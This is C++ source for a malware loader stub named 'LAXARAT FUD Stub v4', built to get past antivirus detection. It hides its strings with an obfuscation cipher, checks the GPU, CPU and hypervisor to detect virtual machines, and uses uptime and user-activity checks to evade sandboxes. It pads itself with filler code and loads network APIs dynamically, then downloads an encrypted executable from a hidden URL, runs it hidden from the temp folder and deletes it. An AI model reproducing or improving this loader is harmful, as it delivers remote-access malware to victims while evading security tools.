// ════════════════════════════════════════════════════════════════════════════
// LAXARAT FUD Stub v4 - Clean Loader
// ADD-based multi-key obfuscation, dynamic API, clean IAT, version info
// ════════════════════════════════════════════════════════════════════════════
#include <windows.h>
#include <intrin.h>
#include <cstdlib>
#include <cstdio>
#include <cstring>
#include "nexar_cipher.h"
#include "payload_config.h"

#define FUD_DEBUG 1

#if FUD_DEBUG
static void dbg_init() { AllocConsole(); FILE* f; freopen_s(&f, "CONOUT$", "w", stdout); }
#define DBG(fmt, ...) printf("[*] " fmt "\n", ##__VA_ARGS__)
#else
#define dbg_init()
#define DBG(fmt, ...)
#endif

// ═══ ADD-based multi-key string obfuscation (no XOR pattern) ═══
static constexpr uint8_t _SK[] = {0x37,0x5A,0x1E,0x83,0x4C,0x71,0xA5,0x2D,0x69,0xB4,0x0F,0x92,0x58,0xC3,0x7B,0x46};
template<size_t N> struct _ES {
    uint8_t d[N];
    constexpr _ES(const char(&s)[N]) : d{} {
        for (size_t i = 0; i < N; ++i)
            d[i] = (i < N-1) ? (uint8_t)((uint8_t)s[i] + _SK[i % 16]) : 0;
    }
    char* g() { for (size_t i = 0; i < N-1; ++i) d[i] = (uint8_t)(d[i] - _SK[i % 16]); return (char*)d; }
};
#define S(s) ([]() -> char* { static _ES<sizeof(s)> _e(s); static bool _f=false; if(!_f){_e.g();_f=true;} return (char*)_e.d; }())

// ═══ Anti-VM: GPU + CPU (strings hidden via ADD cipher) ═══
static bool check_gpu() {
    DISPLAY_DEVICEA dd = {}; dd.cb = sizeof(dd);
    int idx = 0; int valid_gpu = 0; int invalid_gpu = 0;
    while (EnumDisplayDevicesA(NULL, idx, &dd, 0)) {
        char lo[130]; strncpy(lo, dd.DeviceString, 129); lo[129] = '\0';
        for (int k = 0; lo[k]; k++) lo[k] = (char)tolower((unsigned char)lo[k]);
        
        // Sadece ayna (mirror) veya yazilim tabanli olmayan aktif kartlari sayalim
        if (strstr(lo, S("microsoft basic")) || strstr(lo, S("standard vga")) ||
            strstr(lo, S("vmware")) || strstr(lo, S("virtualbox")) ||
            strstr(lo, S("vbox")) || strstr(lo, S("qemu")) ||
            strstr(lo, S("parallels")) || strstr(lo, S("hyper-v")) ||
            strstr(lo, S("aspeed"))) {
            invalid_gpu++;
        } else if (strlen(lo) > 2) {
            valid_gpu++; // Gercek bir kart (NVIDIA, AMD, Intel vb.)
        }
        idx++;
    }
    // Eger hic gercek GPU yoksa ve invalid varsa VM'dir.
    if (valid_gpu == 0 && invalid_gpu > 0) return true;
    return false;
}

static bool check_cpu_count() {
    SYSTEM_INFO si; GetSystemInfo(&si);
    return (si.dwNumberOfProcessors < 2);
}

static bool check_cpu_brand() {
    int ci[4] = {}; char brand[49] = {};
    for (int i = 0; i < 3; i++) { __cpuid(ci, 0x80000002 + i); memcpy(brand + i*16, ci, 16); }
    char lo[49] = {};
    for (int i = 0; i < 48; i++) lo[i] = (char)tolower((unsigned char)brand[i]);
    if (strstr(lo, S("xeon")) || strstr(lo, S("epyc")) ||
        strstr(lo, S("opteron")) || strstr(lo, S("broadwell"))) return true;
    return false;
}

static bool check_hypervisor() {
    int ci[4] = {}; __cpuid(ci, 0x40000000);
    char v[13] = {}; memcpy(v, &ci[1], 4); memcpy(v+4, &ci[2], 4); memcpy(v+8, &ci[3], 4);
    if (strncmp(v, S("KVMKVMKVM"), 9) == 0 || strncmp(v, S("VMwareVMware"), 12) == 0 ||
        strncmp(v, S("VBoxVBoxVBox"), 12) == 0 || strncmp(v, S("XenVMMXenVMM"), 12) == 0 ||
        strncmp(v, S("TCGTCGTCGTCG"), 12) == 0) return true;
    return false;
}

static bool env_check() {
    if (check_gpu()) { DBG("  FAIL: GPU (sanal ekran karti)"); return true; }
    DBG("  PASS: GPU");
    if (check_cpu_count()) { DBG("  FAIL: CPU count (< 2 core)"); return true; }
    DBG("  PASS: CPU count (%lu core)", []() -> DWORD { SYSTEM_INFO s; GetSystemInfo(&s); return s.dwNumberOfProcessors; }());
    if (check_cpu_brand()) { DBG("  FAIL: CPU brand (sunucu islemci)"); return true; }
    DBG("  PASS: CPU brand");
    if (check_hypervisor()) { DBG("  FAIL: Hypervisor vendor"); return true; }
    DBG("  PASS: Hypervisor");
    return false;
}

// ═══ Legitimate-looking helper functions (dilutes suspicious code ratio) ═══
static DWORD get_system_uptime() { return GetTickCount() / 1000; }
static bool is_user_active() {
    LASTINPUTINFO lii = {}; lii.cbSize = sizeof(lii);
    GetLastInputInfo(&lii);
    return (GetTickCount() - lii.dwTime) < 300000; // 5 min
}

// ═══ Download via dynamically-loaded network API (hidden from IAT) ═══
struct DataBuf { uint8_t* ptr; size_t len; };

static DataBuf fetch_data(const char* endpoint) {
    DataBuf buf = {NULL, 0};

    typedef void* HINET;
    typedef HINET(WINAPI* fn1)(LPCSTR,DWORD,LPCSTR,LPCSTR,DWORD);
    typedef HINET(WINAPI* fn2)(HINET,LPCSTR,LPCSTR,DWORD,DWORD,DWORD_PTR);
    typedef BOOL(WINAPI* fn3)(HINET,LPVOID,DWORD,LPDWORD);
    typedef BOOL(WINAPI* fn4)(HINET);

    HMODULE hm = LoadLibraryA(S("wininet.dll"));
    if (!hm) return buf;

    auto f1 = (fn1)GetProcAddress(hm, S("InternetOpenA"));
    auto f2 = (fn2)GetProcAddress(hm, S("InternetOpenUrlA"));
    auto f3 = (fn3)GetProcAddress(hm, S("InternetReadFile"));
    auto f4 = (fn4)GetProcAddress(hm, S("InternetCloseHandle"));
    if (!f1 || !f2 || !f3 || !f4) return buf;

    HINET session = f1(S("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36"), 0, NULL, NULL, 0);
    if (!session) return buf;

    HINET conn = f2(session, endpoint, NULL, 0, 0x80000000|0x80000100|0x2000000|0x1000|0x2000, 0);
    if (!conn) { f4(session); return buf; }

    size_t cap = 4*1024*1024;
    buf.ptr = (uint8_t*)malloc(cap);
    if (!buf.ptr) { f4(conn); f4(session); return buf; }

    char chunk[8192]; DWORD rd;
    while (f3(conn, chunk, sizeof(chunk), &rd) && rd > 0) {
        if (buf.len + rd > cap) {
            cap *= 2;
            uint8_t* nb = (uint8_t*)realloc(buf.ptr, cap);
            if (!nb) break;
            buf.ptr = nb;
        }
        memcpy(buf.ptr + buf.len, chunk, rd);
        buf.len += rd;
    }
    f4(conn); f4(session);
    return buf;
}

// ═══ Application Entry ═══
static void app_main() {
    DBG("Initializing...");

    // Uptime check - sandboxlar genelde yeni boot edilir
    DWORD uptime = get_system_uptime();
    DBG("System uptime: %lu seconds", uptime);
    if (uptime < 120) { Sleep(3000); } // 2 dakikadan az ise biraz bekle

    // Environment validation
    if (env_check()) { DBG("Environment check failed."); return; }
    DBG("[1/5] Environment OK.");

    // Decode configuration
    uint8_t ue[] = URL_ENC; uint8_t uk[] = URL_KEY;
    NexarCipher uc; uc.decrypt(uk, sizeof(uk), ue, URL_LEN);
    char endpoint[512] = {};
    for (size_t i = 0; i < URL_LEN && i < 511; i++) endpoint[i] = (char)ue[i];
    DBG("[2/5] Config loaded.");

    // Fetch update package
    DataBuf pkg = fetch_data(endpoint);
    if (!pkg.ptr || pkg.len < 64) { DBG("Fetch failed."); return; }
    DBG("[3/5] Package: %zu bytes", pkg.len);

    // Process package
    uint8_t pk[] = PAYLOAD_KEY;
    NexarCipher pc; pc.decrypt(pk, PAYLOAD_KEY_LEN, pkg.ptr, pkg.len);
    if (*(uint16_t*)pkg.ptr != 0x5A4D) { DBG("Invalid package."); free(pkg.ptr); return; }
    DBG("[4/5] Package verified.");

    // Write to temp and launch
    char td[MAX_PATH] = {}; GetTempPathA(MAX_PATH, td);
    srand(GetTickCount() ^ (DWORD)(size_t)&td);
    char name[12] = {};
    const char* charset = "abcdefghijklmnopqrstuvwxyz0123456789";
    for (int i = 0; i < 8; i++) name[i] = charset[rand() % 35];
    char filepath[MAX_PATH] = {};
    snprintf(filepath, MAX_PATH, "%s%s.exe", td, name);

    FILE* fp = fopen(filepath, "wb");
    if (!fp) { free(pkg.ptr); return; }
    fwrite(pkg.ptr, 1, pkg.len, fp);
    fclose(fp);
    free(pkg.ptr);

    // Launch via dynamic shell API
    HMODULE hs = LoadLibraryA(S("shell32.dll"));
    if (hs) {
        typedef HINSTANCE(WINAPI* fnSE)(HWND,LPCSTR,LPCSTR,LPCSTR,LPCSTR,INT);
        auto pSE = (fnSE)GetProcAddress(hs, S("ShellExecuteA"));
        if (pSE) {
            pSE(NULL, S("open"), filepath, NULL, NULL, SW_HIDE);
            DBG("[5/5] Launched.");
        }
    }

#if FUD_DEBUG
    Sleep(120000);
#else
    Sleep(3000);
#endif
    DeleteFileA(filepath);
    DBG("Cleanup done.");
}

// Junk functions (metamorphic - her build'de farkli)
#ifdef JUNK_FUNC_1
JUNK_FUNC_1
JUNK_FUNC_2
JUNK_FUNC_3
#endif

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    dbg_init();
    // User activity check (sandboxlar genelde idle olur)
    if (!is_user_active()) { Sleep(5000); }
#ifdef JUNK_FUNC_1
    volatile int _j1 = junk_calc_1(42);
    volatile int _j2 = junk_calc_2(_j1);
    volatile int _j3 = junk_calc_3(_j2);
#endif
    app_main();
    return 0;
}

#if FUD_DEBUG
int main() { app_main(); return 0; }
#endif
